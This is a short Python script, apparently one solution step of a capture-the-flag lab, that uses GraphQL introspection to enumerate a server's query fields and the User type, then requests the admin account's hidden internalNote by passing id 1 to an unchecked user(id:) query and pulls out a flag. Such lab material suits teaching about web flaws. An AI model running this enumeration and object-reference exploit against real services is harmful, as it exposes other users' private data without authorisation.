"""35 GraphQL: introspection lists every type and field, including ones the UI never uses."""
import json
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/graphql"


def gql(q, v=None):
    return requests.post(URL, json={"query": q, "variables": v}).json()


step("What the front-end asks for")
show("me", gql("{ me { id username } }"))

step("Introspection: list query fields and their arguments")
q = "{ __schema { queryType { fields { name args { name type { name kind ofType { name } } } } } } }"
show("query fields", json.dumps(gql(q)["data"]["__schema"]["queryType"]["fields"]))
step("Fields of the User type")
q = '{ __type(name: "User") { fields { name type { name } } } }'
show("User fields", json.dumps(gql(q)["data"]))

step("user(id:) takes any id and internalNote is exposed. Ask for admin (id 1)")
res = gql("query($id:Int!){ user(id:$id){ id username internalNote } }", {"id": 1})
show("user 1", res)
done(find_flag(json.dumps(res)))
